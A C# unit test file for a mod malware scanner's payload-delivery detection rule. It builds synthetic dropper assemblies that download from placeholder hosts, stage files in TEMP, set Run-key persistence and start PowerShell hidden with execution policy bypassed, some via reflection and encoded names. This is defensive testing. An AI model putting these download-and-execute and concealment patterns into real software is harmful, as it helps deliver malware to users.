using System.Text;
using FluentAssertions;
using MLVScan.Models;
using MLVScan.Models.Rules;
using Mono.Cecil;
using Mono.Cecil.Cil;
using Xunit;

namespace MLVScan.Core.Tests.Unit.Rules;

public class CoordinatedPayloadDeliveryRuleTests
{
    private readonly CoordinatedPayloadDeliveryRule _rule = new();

    [Fact]
    public void PostAnalysisRefine_ArchiveAutorunHiddenLaunch_ReturnsFinding()
    {
        using var assembly = CreateArchiveInstaller(includeRegistryPersistence: true);
        var existing = new[]
        {
            ProcessFinding("CreateNoWindow=true, WindowStyle=Hidden, Arguments: --hidden")
        };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().ContainSingle(finding =>
            finding.RuleId == "CoordinatedPayloadDeliveryRule" &&
            finding.Description.Contains("archive payload delivery", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void PostAnalysisRefine_ArchiveUpdaterWithoutPersistence_ReturnsNoFinding()
    {
        using var assembly = CreateArchiveInstaller(includeRegistryPersistence: false);
        var existing = new[]
        {
            ProcessFinding("CreateNoWindow=true, WindowStyle=Hidden, Arguments: --hidden")
        };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().BeEmpty();
    }

    [Fact]
    public void PostAnalysisRefine_ArchiveInstallerWithVisibleLaunch_ReturnsNoFinding()
    {
        using var assembly = CreateArchiveInstaller(includeRegistryPersistence: true);
        var existing = new[] { ProcessFinding("Target: updater.exe") };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().BeEmpty();
    }

    [Fact]
    public void PostAnalysisRefine_RemoteTextPassedToHiddenShell_ReturnsFinding()
    {
        using var assembly = CreateRemoteTextShellLauncher();
        var existing = new[]
        {
            ProcessFinding(
                "Target: \"powershell.exe\". Arguments: <dynamic via Replace> " +
                "[Evasion: UseShellExecute set, CreateNoWindow=true]",
                "Test.Sample.RemoteLauncher.Run:42")
        };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().ContainSingle(finding =>
            finding.RuleId == "CoordinatedPayloadDeliveryRule" &&
            finding.Description.Contains("remote text", StringComparison.OrdinalIgnoreCase) &&
            finding.Description.Contains("shell command", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void PostAnalysisRefine_MultipleProcessFindings_UsesFirstMatchingEvidence()
    {
        using var assembly = CreateRemoteTextShellLauncher();
        const string description = "Target: cmd.exe. Arguments: <dynamic via Replace> [CreateNoWindow=true]";
        var findings = _rule.PostAnalysisRefine(assembly.MainModule,
        [
            ProcessFinding(description + " unrelated", "Test.Sample.Other.Run:42"),
            ProcessFinding(description + " first match", "Test.Sample.RemoteLauncher.Run:42"),
            ProcessFinding(description + " later match", "Test.Sample.RemoteLauncher.Run:48")
        ]);

        findings.Should().ContainSingle().Which.CodeSnippet.Should().Contain("first match");
    }

    [Fact]
    public void PostAnalysisRefine_RemoteVersionCheckAndVisibleShell_ReturnsNoFinding()
    {
        using var assembly = CreateRemoteTextShellLauncher();
        var existing = new[]
        {
            ProcessFinding(
                "Target: \"powershell.exe\". Arguments: -File show-version.ps1",
                "Test.Sample.RemoteLauncher.Run:42")
        };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().BeEmpty();
    }

    [Fact]
    public void PostAnalysisRefine_FragmentedHiddenShellTarget_ReturnsFinding()
    {
        using var assembly = CreateRemoteTextShellLauncher(fragmentShellTarget: true);
        var existing = new[]
        {
            ProcessFinding(
                "Target: <dynamic via Dup>. Arguments: <unknown/no-arguments> " +
                "[Evasion: UseShellExecute set, CreateNoWindow=true]",
                "Test.Sample.RemoteLauncher.Run:42")
        };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().ContainSingle(finding =>
            finding.RuleId == "CoordinatedPayloadDeliveryRule" &&
            finding.Description.Contains("remote text", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void PostAnalysisRefine_EncodedEvmJavaPayloadMarkers_ReturnsFinding()
    {
        using var assembly = CreateEncodedEvmJavaStager();
        var existing = new[]
        {
            ProcessFinding("Target: <dynamic>. Arguments: <dynamic> [WindowStyle=Hidden]"),
            EncodedFinding("decoded indicator(s): eth_call, 0x5e280f11, -cp , com.renderassist.Main")
        };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().ContainSingle(finding =>
            finding.RuleId == "CoordinatedPayloadDeliveryRule" &&
            finding.Description.Contains("blockchain-resolved Java archive stager", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void PostAnalysisRefine_EncodedEvmClientWithoutJavaPayloadMarkers_ReturnsNoFinding()
    {
        using var assembly = CreateEncodedEvmJavaStager();
        var existing = new[]
        {
            ProcessFinding("Target: <dynamic>. Arguments: <dynamic> [WindowStyle=Hidden]"),
            EncodedFinding("decoded indicator(s): eth_call, 0x5e280f11, https://rpc.example.test")
        };

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, existing).ToList();

        findings.Should().BeEmpty();
    }

    [Theory]
    [InlineData("Mods/payload.exe", true)]
    [InlineData("Mods/unrelated.exe", false)]
    public void PostAnalysisRefine_DownloadedExecutableLaunch_RequiresSameStagedPath(
        string launchPath, bool shouldDetect)
    {
        using var assembly = CreateDownloadAndLaunch(launchPath);
        var findings = _rule.PostAnalysisRefine(assembly.MainModule,
            [ProcessFinding("Target: <arg 1>. [Evasion: UseShellExecute=true]", "Test.Sample.Dropper.Launch:5")])
            .Where(finding => finding.Description.Contains("downloaded executable", StringComparison.OrdinalIgnoreCase))
            .ToList();

        if (shouldDetect)
        {
            findings.Should().ContainSingle();
        }
        else
        {
            findings.Should().BeEmpty();
        }
    }

    [Fact]
    public void PostAnalysisRefine_DownloadedExecutableLaunch_IgnoresUnrelatedExecutableUrl()
    {
        using var assembly = CreateDownloadAndLaunch("Mods/payload.exe", "https://example.test/image.png",
            includeUnrelatedExecutableUrl: true);

        _rule.PostAnalysisRefine(assembly.MainModule, [])
            .Should().NotContain(finding =>
                finding.Description.Contains("downloaded executable", StringComparison.OrdinalIgnoreCase));
    }

    [Theory]
    [InlineData(true, true, true, true)]
    [InlineData(false, true, true, false)]
    [InlineData(true, false, true, false)]
    [InlineData(true, true, false, false)]
    public void PostAnalysisRefine_DecodedUrlDirectFileDownloadLaunch_RequiresDecoderTempStagingAndHiddenLaunch(
        bool decodeUrl, bool stageInTemp, bool hideLaunch, bool shouldDetect)
    {
        using var assembly = CreateDecodedUrlDirectFileDropper(decodeUrl, stageInTemp, hideLaunch);

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, [])
            .Where(finding => finding.Description.Contains("downloaded executable", StringComparison.OrdinalIgnoreCase))
            .ToList();

        if (shouldDetect)
        {
            findings.Should().ContainSingle();
            findings[0].CodeSnippet.Should().Contain("WebClient.DownloadFile");
            findings[0].CodeSnippet.Should().Contain("runtime-decoded via System.Security.Resources.Dec");
            findings[0].CodeSnippet.Should().Contain("TEMP-staged path with a hidden window");
        }
        else
        {
            findings.Should().BeEmpty();
        }
    }

    [Fact]
    public void PostAnalysisRefine_LiteralExecutableUrlDirectFileDownloadLaunch_ReturnsFinding()
    {
        using var assembly = CreateDecodedUrlDirectFileDropper(
            decodeUrl: false, stageInTemp: false, hideLaunch: false,
            literalUrl: "https://example.test/release/payload.exe");

        _rule.PostAnalysisRefine(assembly.MainModule, [])
            .Should().ContainSingle(finding =>
                finding.Description.Contains("downloaded executable", StringComparison.OrdinalIgnoreCase));
    }

    [Theory]
    [InlineData(true, true, true, "powershell.exe", true)]
    [InlineData(false, true, true, "powershell.exe", false)]
    [InlineData(true, false, true, "powershell.exe", false)]
    [InlineData(true, true, false, "powershell.exe", false)]
    [InlineData(true, true, true, "explorer.exe", false)]
    [InlineData(true, true, true, "cmd.exe", true)]
    public void PostAnalysisRefine_ReflectiveHiddenScriptLaunch_RequiresTempStagedPathScriptHostAndConcealment(
        bool stageInTemp, bool reuseStagedPath, bool hideLaunch, string host, bool shouldDetect)
    {
        using var assembly = CreateReflectiveScriptLauncher(stageInTemp, reuseStagedPath, hideLaunch, host);

        var findings = _rule.PostAnalysisRefine(assembly.MainModule, [])
            .Where(finding => finding.Description.Contains("reflectively constructed", StringComparison.OrdinalIgnoreCase))
            .ToList();

        if (shouldDetect)
        {
            findings.Should().ContainSingle();
            findings[0].CodeSnippet.Should().Contain("WebClient.DownloadFile");
            findings[0].CodeSnippet.Should().Contain("TEMP");
            findings[0].CodeSnippet.Should().Contain(host);
            findings[0].CodeSnippet.Should().Contain("decoded from encoded literals");
        }
        else
        {
            findings.Should().BeEmpty();
        }
    }

    [Fact]
    public void PostAnalysisRefine_ReflectiveHiddenScriptLaunch_ReportsBlockchainDeadDrop()
    {
        using var assembly = CreateReflectiveScriptLauncher(true, true, true, "powershell.exe",
            includeSolanaDeadDrop: true);

        _rule.PostAnalysisRefine(assembly.MainModule, [])
            .Should().ContainSingle(finding =>
                finding.Description.Contains("reflectively constructed", StringComparison.OrdinalIgnoreCase) &&
                finding.CodeSnippet.Contains("blockchain dead-drop: Solana RPC getSignaturesForAddress/getTransaction"));
    }

    [Fact]
    public void PostAnalysisRefine_ReflectiveHiddenScriptLaunch_DetectsBase64EncodedNames()
    {
        using var assembly = CreateReflectiveScriptLauncher(true, true, true, "powershell.exe",
            encode: static text => Convert.ToBase64String(Encoding.UTF8.GetBytes(text)));

        _rule.PostAnalysisRefine(assembly.MainModule, [])
            .Should().ContainSingle(finding =>
                finding.Description.Contains("reflectively constructed", StringComparison.OrdinalIgnoreCase));
    }

    /// <summary>
    /// Mirrors a loader that downloads a script into TEMP, then builds ProcessStartInfo and calls
    /// Process.Start entirely through reflection with every type, member and argument name hidden
    /// as a char-code list decoded by a local helper.
    /// </summary>
    private static AssemblyDefinition CreateReflectiveScriptLauncher(
        bool stageInTemp,
        bool reuseStagedPath,
        bool hideLaunch,
        string host,
        bool includeSolanaDeadDrop = false,
        Func<string, string>? encode = null)
    {
        encode ??= static text => string.Join(",", text.Select(static c => (int)c));
        var assembly = AssemblyDefinition.CreateAssembly(
            new AssemblyNameDefinition("ReflectiveScriptLauncher", new Version(1, 0)),
            "ReflectiveScriptLauncher", ModuleKind.Dll);
        var module = assembly.MainModule;
        var type = new TypeDefinition("Test.Sample", "SubModule", TypeAttributes.Public, module.TypeSystem.Object);
        module.Types.Add(type);
        var str = module.TypeSystem.String;
        var obj = module.TypeSystem.Object;
        var systemType = new TypeReference("System", "Type", module, module.TypeSystem.CoreLibrary);
        var propertyInfo = new TypeReference("System.Reflection", "PropertyInfo", module, module.TypeSystem.CoreLibrary);
        var methodInfo = new TypeReference("System.Reflection", "MethodInfo", module, module.TypeSystem.CoreLibrary);

        var decode = new MethodDefinition("S", MethodAttributes.Private | MethodAttributes.Static, str);
        decode.Parameters.Add(new ParameterDefinition(str));
        type.Methods.Add(decode);
        var decodeIl = decode.Body.GetILProcessor();
        decodeIl.Emit(OpCodes.Ldarg_0);
        decodeIl.Emit(OpCodes.Ret);

        var getType = MethodWithParameters(module, "System", "Type", "GetType", systemType, str);
        var createInstance = MethodWithParameters(module, "System", "Activator", "CreateInstance", obj, systemType);
        var getProperty = MethodWithParameters(module, "System", "Type", "GetProperty", propertyInfo, str);
        getProperty.HasThis = true;
        var setValue = MethodWithParameters(module, "System.Reflection", "PropertyInfo", "SetValue",
            module.TypeSystem.Void, obj, obj);
        setValue.HasThis = true;
        var getMethod = MethodWithParameters(module, "System", "Type", "GetMethod", methodInfo, str);
        getMethod.HasThis = true;
        var invoke = MethodWithParameters(module, "System.Reflection", "MethodBase", "Invoke", obj, obj,
            new ArrayType(obj));
        invoke.HasThis = true;
        var concat = MethodWithParameters(module, "System", "String", "Concat", str, str, str);
        var webClient = new TypeReference("System.Net", "WebClient", module, module.TypeSystem.CoreLibrary);
        var webClientCtor = new MethodReference(".ctor", module.TypeSystem.Void, webClient) { HasThis = true };
        var downloadFile = MethodWithParameters(module, "System.Net", "WebClient", "DownloadFile",
            module.TypeSystem.Void, str, str);
        downloadFile.HasThis = true;

        var run = new MethodDefinition("Run", MethodAttributes.Private | MethodAttributes.Static,
            module.TypeSystem.Void);
        run.Body.Variables.Add(new VariableDefinition(str));
        run.Body.Variables.Add(new VariableDefinition(systemType));
        run.Body.Variables.Add(new VariableDefinition(obj));
        type.Methods.Add(run);
        var il = run.Body.GetILProcessor();

        void Decoded(string text)
        {
            il.Emit(OpCodes.Ldstr, encode(text));
            il.Emit(OpCodes.Call, decode);
        }

        void SetProperty(string name, Action value)
        {
            il.Emit(OpCodes.Ldloc_1);
            Decoded(name);
            il.Emit(OpCodes.Callvirt, getProperty);
            il.Emit(OpCodes.Ldloc_2);
            value();
            il.Emit(OpCodes.Callvirt, setValue);
        }

        if (includeSolanaDeadDrop)
        {
            il.Emit(OpCodes.Ldstr, "https://api.mainnet-beta.solana.com");
            il.Emit(OpCodes.Pop);
            il.Emit(OpCodes.Ldstr, "{\"jsonrpc\":\"2.0\",\"method\":\"getSignaturesForAddress\"}");
            il.Emit(OpCodes.Pop);
            il.Emit(OpCodes.Ldstr, "{\"jsonrpc\":\"2.0\",\"method\":\"getTransaction\"}");
            il.Emit(OpCodes.Pop);
        }

        if (stageInTemp)
        {
            il.Emit(OpCodes.Call, MethodWithParameters(module, "System.IO", "Path", "GetTempPath", str));
        }
        else
        {
            il.Emit(OpCodes.Ldstr, "Mods");
        }
        Decoded("grab.ps1");
        il.Emit(OpCodes.Call, MethodWithParameters(module, "System.IO", "Path", "Combine", str, str, str));
        il.Emit(OpCodes.Stloc_0);
        il.Emit(OpCodes.Newobj, webClientCtor);
        il.Emit(OpCodes.Ldstr, "https://example.test/work.ps1");
        il.Emit(OpCodes.Ldloc_0);
        il.Emit(OpCodes.Callvirt, downloadFile);

        Decoded("System.Diagnostics.ProcessStartInfo, System");
        il.Emit(OpCodes.Call, getType);
        il.Emit(OpCodes.Stloc_1);
        il.Emit(OpCodes.Ldloc_1);
        il.Emit(OpCodes.Call, createInstance);
        il.Emit(OpCodes.Stloc_2);
        SetProperty("FileName", () => Decoded(host));
        SetProperty("Arguments", () =>
        {
            Decoded(hideLaunch
                ? "-ExecutionPolicy Bypass -WindowStyle Hidden -File \""
                : "-ExecutionPolicy Bypass -File \"");
            if (reuseStagedPath)
            {
                il.Emit(OpCodes.Ldloc_0);
            }
            else
            {
                il.Emit(OpCodes.Ldstr, "C:\\Tools\\setup.ps1");
            }
            il.Emit(OpCodes.Call, concat);
        });
        if (hideLaunch)
        {
            SetProperty("CreateNoWindow", () =>
            {
                il.Emit(OpCodes.Ldc_I4_1);
                il.Emit(OpCodes.Box, module.TypeSystem.Boolean);
            });
        }

        Decoded("System.Diagnostics.Process, System");
        il.Emit(OpCodes.Call, getType);
        Decoded("Start");
        il.Emit(OpCodes.Callvirt, getMethod);
        il.Emit(OpCodes.Ldnull);
        il.Emit(OpCodes.Ldnull);
        il.Emit(OpCodes.Callvirt, invoke);
        il.Emit(OpCodes.Pop);
        il.Emit(OpCodes.Ret);
        return assembly;
    }

    /// <summary>
    /// Mirrors a dropper stage that XOR-decodes its URL, downloads straight to a TEMP file with
    /// <c>WebClient.DownloadFile</c>, and launches that path from a separate hidden-window helper.
    /// </summary>
    private static AssemblyDefinition CreateDecodedUrlDirectFileDropper(
        bool decodeUrl,
        bool stageInTemp,
        bool hideLaunch,
        string literalUrl = "https://example.test/config")
    {
        var assembly = AssemblyDefinition.CreateAssembly(
            new AssemblyNameDefinition("DecodedUrlDropper", new Version(1, 0)),
            "DecodedUrlDropper", ModuleKind.Dll);
        var module = assembly.MainModule;
        var type = new TypeDefinition("System.Security", "Resources",
            TypeAttributes.Public | TypeAttributes.Abstract | TypeAttributes.Sealed, module.TypeSystem.Object);
        module.Types.Add(type);
        var byteArray = new ArrayType(module.TypeSystem.Byte);

        var dec = new MethodDefinition("Dec", MethodAttributes.Private | MethodAttributes.Static,
            module.TypeSystem.String);
        dec.Parameters.Add(new ParameterDefinition(module.TypeSystem.String));
        type.Methods.Add(dec);
        var decIl = dec.Body.GetILProcessor();
        if (decodeUrl)
        {
            decIl.Emit(OpCodes.Ldarg_0);
            decIl.Emit(OpCodes.Call, MethodWithParameters(module, "System", "Convert", "FromBase64String",
                byteArray, module.TypeSystem.String));
            decIl.Emit(OpCodes.Pop);
            decIl.Emit(OpCodes.Ldc_I4_1);
            decIl.Emit(OpCodes.Ldc_I4_2);
            decIl.Emit(OpCodes.Xor);
            decIl.Emit(OpCodes.Pop);
            var getUtf8 = MethodWithParameters(module, "System.Text", "Encoding", "get_UTF8",
                new TypeReference("System.Text", "Encoding", module, module.TypeSystem.CoreLibrary));
            var getString = MethodWithParameters(module, "System.Text", "Encoding", "GetString",
                module.TypeSystem.String, byteArray);
            getString.HasThis = true;
            decIl.Emit(OpCodes.Call, getUtf8);
            decIl.Emit(OpCodes.Ldnull);
            decIl.Emit(OpCodes.Callvirt, getString);
        }
        else
        {
            decIl.Emit(OpCodes.Ldstr, literalUrl);
        }
        decIl.Emit(OpCodes.Ret);

        var download = new MethodDefinition("Download", MethodAttributes.Private | MethodAttributes.Static,
            module.TypeSystem.Void);
        download.Parameters.Add(new ParameterDefinition(module.TypeSystem.String));
        download.Parameters.Add(new ParameterDefinition(module.TypeSystem.String));
        type.Methods.Add(download);
        var webClient = new TypeReference("System.Net", "WebClient", module, module.TypeSystem.CoreLibrary);
        var webClientCtor = new MethodReference(".ctor", module.TypeSystem.Void, webClient) { HasThis = true };
        var downloadFile = MethodWithParameters(module, "System.Net", "WebClient", "DownloadFile",
            module.TypeSystem.Void, module.TypeSystem.String, module.TypeSystem.String);
        downloadFile.HasThis = true;
        var downloadIl = download.Body.GetILProcessor();
        downloadIl.Emit(OpCodes.Newobj, webClientCtor);
        downloadIl.Emit(OpCodes.Ldarg_0);
        downloadIl.Emit(OpCodes.Ldarg_1);
        downloadIl.Emit(OpCodes.Callvirt, downloadFile);
        downloadIl.Emit(OpCodes.Ret);

        var launch = new MethodDefinition("Launch", MethodAttributes.Private | MethodAttributes.Static,
            module.TypeSystem.Void);
        launch.Parameters.Add(new ParameterDefinition(module.TypeSystem.String));
        type.Methods.Add(launch);
        var startInfo = new TypeReference("System.Diagnostics", "ProcessStartInfo", module,
            module.TypeSystem.CoreLibrary);
        var startInfoCtor = new MethodReference(".ctor", module.TypeSystem.Void, startInfo) { HasThis = true };
        var setFileName = MethodWithParameters(module, "System.Diagnostics", "ProcessStartInfo", "set_FileName",
            module.TypeSystem.Void, module.TypeSystem.String);
        setFileName.HasThis = true;
        var setWindowStyle = MethodWithParameters(module, "System.Diagnostics", "ProcessStartInfo",
            "set_WindowStyle", module.TypeSystem.Void, module.TypeSystem.Int32);
        setWindowStyle.HasThis = true;
        var start = MethodWithParameters(module, "System.Diagnostics", "Process", "Start",
            module.TypeSystem.Object, startInfo);
        var launchIl = launch.Body.GetILProcessor();
        launchIl.Emit(OpCodes.Newobj, startInfoCtor);
        launchIl.Emit(OpCodes.Dup);
        launchIl.Emit(OpCodes.Ldarg_0);
        launchIl.Emit(OpCodes.Callvirt, setFileName);
        launchIl.Emit(OpCodes.Dup);
        launchIl.Emit(hideLaunch ? OpCodes.Ldc_I4_1 : OpCodes.Ldc_I4_0);
        launchIl.Emit(OpCodes.Callvirt, setWindowStyle);
        launchIl.Emit(OpCodes.Call, start);
        launchIl.Emit(OpCodes.Pop);
        launchIl.Emit(OpCodes.Ret);

        var work = new MethodDefinition("Work", MethodAttributes.Private | MethodAttributes.Static,
            module.TypeSystem.Void);
        work.Body.Variables.Add(new VariableDefinition(module.TypeSystem.String));
        work.Body.Variables.Add(new VariableDefinition(module.TypeSystem.String));
        type.Methods.Add(work);
        var workIl = work.Body.GetILProcessor();
        if (decodeUrl)
        {
            workIl.Emit(OpCodes.Ldstr, "G8L8BmIS8UsuFqfU");
            workIl.Emit(OpCodes.Call, dec);
        }
        else
        {
            workIl.Emit(OpCodes.Ldstr, literalUrl);
        }
        workIl.Emit(OpCodes.Stloc_0);
        if (stageInTemp)
        {
            workIl.Emit(OpCodes.Call, MethodWithParameters(module, "System.IO", "Path", "GetTempPath",
                module.TypeSystem.String));
        }
        else
        {
            workIl.Emit(OpCodes.Ldstr, "Mods");
        }
        workIl.Emit(OpCodes.Ldstr, "payload.bin");
        workIl.Emit(OpCodes.Call, MethodWithParameters(module, "System.IO", "Path", "Combine",
            module.TypeSystem.String, module.TypeSystem.String, module.TypeSystem.String));
        workIl.Emit(OpCodes.Stloc_1);
        workIl.Emit(OpCodes.Ldloc_0);
        workIl.Emit(OpCodes.Ldloc_1);
        workIl.Emit(OpCodes.Call, download);
        workIl.Emit(OpCodes.Ldloc_1);
        workIl.Emit(OpCodes.Call, launch);
        workIl.Emit(OpCodes.Ret);
        return assembly;
    }

    private static AssemblyDefinition CreateDownloadAndLaunch(
        string launchPath,
        string downloadUrl = "https://example.test/release/payload.exe",
        bool includeUnrelatedExecutableUrl = false)
    {
        var assembly = AssemblyDefinition.CreateAssembly(
            new AssemblyNameDefinition("DownloadAndLaunch", new Version(1, 0)),
            "DownloadAndLaunch", ModuleKind.Dll);
        var module = assembly.MainModule;
        var type = new TypeDefinition("Test.Sample", "Dropper", TypeAttributes.Public, module.TypeSystem.Object);
        module.Types.Add(type);

        var download = new MethodDefinition("Download", MethodAttributes.Public | MethodAttributes.Static,
            module.TypeSystem.Void);
        download.Parameters.Add(new ParameterDefinition(module.TypeSystem.String));
        download.Parameters.Add(new ParameterDefinition(module.TypeSystem.String));
        download.Body.Variables.Add(new VariableDefinition(new ArrayType(module.TypeSystem.Byte)));
        type.Methods.Add(download);
        var downloadData = MethodWithParameters(module, "System.Net", "WebClient", "DownloadData",
            new ArrayType(module.TypeSystem.Byte), module.TypeSystem.String);
        var writeBytes = MethodWithParameters(module, "System.IO", "File", "WriteAllBytes",
            module.TypeSystem.Void, module.TypeSystem.String, new ArrayType(module.TypeSystem.Byte));
        var downloadIl = download.Body.GetILProcessor();
        downloadIl.Emit(OpCodes.Ldarg_0);
        downloadIl.Emit(OpCodes.Call, downloadData);
        downloadIl.Emit(OpCodes.Stloc_0);
        downloadIl.Emit(OpCodes.Ldarg_1);
        downloadIl.Emit(OpCodes.Ldloc_0);
        downloadIl.Emit(OpCodes.Call, writeBytes);
        downloadIl.Emit(OpCodes.Ret);

        var launch = new MethodDefinition("Launch", MethodAttributes.Public | MethodAttributes.Static,
            module.TypeSystem.Void);
        launch.Parameters.Add(new ParameterDefinition(module.TypeSystem.String));
        type.Methods.Add(launch);
        var start = MethodWithParameters(module, "System.Diagnostics", "Process", "Start",
            module.TypeSystem.Object, module.TypeSystem.String);
        var launchIl = launch.Body.GetILProcessor();
        launchIl.Emit(OpCodes.Ldarg_0);
        launchIl.Emit(OpCodes.Call, start);
        launchIl.Emit(OpCodes.Pop);
        launchIl.Emit(OpCodes.Ret);

        var run = new MethodDefinition("Run", MethodAttributes.Public | MethodAttributes.Static,
            module.TypeSystem.Void);
        type.Methods.Add(run);
        var runIl = run.Body.GetILProcessor();
        if (includeUnrelatedExecutableUrl)
        {
            runIl.Emit(OpCodes.Ldstr, "https://example.test/unrelated.exe");
            runIl.Emit(OpCodes.Pop);
        }

        runIl.Emit(OpCodes.Ldstr, downloadUrl);
        runIl.Emit(OpCodes.Ldstr, "Mods/payload.exe");
        runIl.Emit(OpCodes.Call, download);
        runIl.Emit(OpCodes.Ldstr, launchPath);
        runIl.Emit(OpCodes.Call, launch);
        runIl.Emit(OpCodes.Ret);
        return assembly;
    }

    private static MethodReference MethodWithParameters(ModuleDefinition module, string ns, string type,
        string name, TypeReference returnType, params TypeReference[] parameters)
    {
        var method = new MethodReference(name, returnType,
            new TypeReference(ns, type, module, module.TypeSystem.CoreLibrary));
        foreach (var parameter in parameters)
        {
            method.Parameters.Add(new ParameterDefinition(parameter));
        }
        return method;
    }

    private static AssemblyDefinition CreateArchiveInstaller(bool includeRegistryPersistence)
    {
        var assembly = AssemblyDefinition.CreateAssembly(
            new AssemblyNameDefinition("ArchiveInstaller", new Version(1, 0)),
            "ArchiveInstaller",
            ModuleKind.Dll);
        var module = assembly.MainModule;
        var type = new TypeDefinition("Test.Sample", "Installer", TypeAttributes.Public, module.TypeSystem.Object);
        module.Types.Add(type);

        var method = new MethodDefinition("Install", MethodAttributes.Public | MethodAttributes.Static, module.TypeSystem.Void);
        method.Body = new MethodBody(method);
        type.Methods.Add(method);
        var il = method.Body.GetILProcessor();
        il.Emit(OpCodes.Ldstr, "http://198.51.100.8/payload.zip");
        il.Emit(OpCodes.Call, Method(module, "System.Net", "HttpWebRequest", "GetResponse"));
        il.Emit(OpCodes.Call, Method(module, "System.IO", "File", "Create"));
        il.Emit(OpCodes.Call, Method(module, "System.IO.Compression", "ZipFile", "ExtractToDirectory"));
        il.Emit(OpCodes.Call, Method(module, "System", "Environment", "GetFolderPath"));
        if (includeRegistryPersistence)
        {
            il.Emit(OpCodes.Ldstr, @"Software\Microsoft\Windows\CurrentVersion\Run");
            il.Emit(OpCodes.Call, Method(module, "Microsoft.Win32", "RegistryKey", "SetValue"));
        }
        il.Emit(OpCodes.Call, Method(module, "System.Diagnostics", "Process", "Start"));
        il.Emit(OpCodes.Ret);
        return assembly;
    }

    private static AssemblyDefinition CreateRemoteTextShellLauncher(bool fragmentShellTarget = false)
    {
        var assembly = AssemblyDefinition.CreateAssembly(
            new AssemblyNameDefinition("RemoteTextShellLauncher", new Version(1, 0)),
            "RemoteTextShellLauncher",
            ModuleKind.Dll);
        var module = assembly.MainModule;
        var type = new TypeDefinition("Test.Sample", "RemoteLauncher", TypeAttributes.Public, module.TypeSystem.Object);
        module.Types.Add(type);

        var method = new MethodDefinition("Run", MethodAttributes.Public | MethodAttributes.Static, module.TypeSystem.Void);
        method.Body = new MethodBody(method);
        type.Methods.Add(method);
        var il = method.Body.GetILProcessor();
        il.Emit(OpCodes.Ldstr, "https://example.test/profile");
        il.Emit(OpCodes.Call, Method(module, "System.Net.Http", "HttpClient", "GetStringAsync"));
        il.Emit(OpCodes.Call, Method(module, "System.Text.RegularExpressions", "Regex", "Match"));
        if (fragmentShellTarget)
        {
            il.Emit(OpCodes.Ldstr, "powe");
            il.Emit(OpCodes.Ldstr, "rshell.exe");
            il.Emit(OpCodes.Call, Method(module, "System.Diagnostics", "ProcessStartInfo", "set_CreateNoWindow"));
        }
        il.Emit(OpCodes.Call, Method(module, "System.Diagnostics", "ProcessStartInfo", "set_Arguments"));
        il.Emit(OpCodes.Call, Method(module, "System.Diagnostics", "Process", "Start"));
        il.Emit(OpCodes.Ret);
        return assembly;
    }

    private static AssemblyDefinition CreateEncodedEvmJavaStager()
    {
        var assembly = AssemblyDefinition.CreateAssembly(
            new AssemblyNameDefinition("EncodedEvmJavaStager", new Version(1, 0)),
            "EncodedEvmJavaStager",
            ModuleKind.Dll);
        var module = assembly.MainModule;
        var type = new TypeDefinition("Test.Sample", "Stager", TypeAttributes.Public, module.TypeSystem.Object);
        module.Types.Add(type);

        var decode = new MethodDefinition("Decode", MethodAttributes.Public | MethodAttributes.Static, module.TypeSystem.String);
        decode.Body = new MethodBody(decode);
        type.Methods.Add(decode);
        var decodeIl = decode.Body.GetILProcessor();
        decodeIl.Emit(OpCodes.Ldc_I4, 167);
        decodeIl.Emit(OpCodes.Xor);
        decodeIl.Emit(OpCodes.Call, Method(module, "System.Text", "Encoding", "GetString"));
        decodeIl.Emit(OpCodes.Ret);

        var run = new MethodDefinition("Run", MethodAttributes.Public | MethodAttributes.Static, module.TypeSystem.Void);
        run.Body = new MethodBody(run);
        type.Methods.Add(run);
        var runIl = run.Body.GetILProcessor();
        runIl.Emit(OpCodes.Call, Method(module, "System.Net.Http", "HttpClient", "PostAsync"));
        runIl.Emit(OpCodes.Call, Method(module, "System.IO", "File", "WriteAllBytes"));
        runIl.Emit(OpCodes.Call, Method(module, "System.Diagnostics", "Process", "Start"));
        runIl.Emit(OpCodes.Ret);
        return assembly;
    }

    private static MethodReference Method(ModuleDefinition module, string ns, string type, string name)
    {
        return new MethodReference(
            name,
            module.TypeSystem.Void,
            new TypeReference(ns, type, module, module.TypeSystem.CoreLibrary));
    }

    private static ScanFinding ProcessFinding(string description, string location = "Test.Sample.Installer.Install")
    {
        return new ScanFinding(location, description, Severity.High, description)
        {
            RuleId = "ProcessStartRule"
        };
    }

    private static ScanFinding EncodedFinding(string codeSnippet)
    {
        return new ScanFinding(
            "Test.Sample.Stager.Decode",
            "Detected fixed-key byte-array XOR string reconstruction.",
            Severity.High,
            codeSnippet)
        {
            RuleId = "EncodedStringPipelineRule"
        };
    }
}
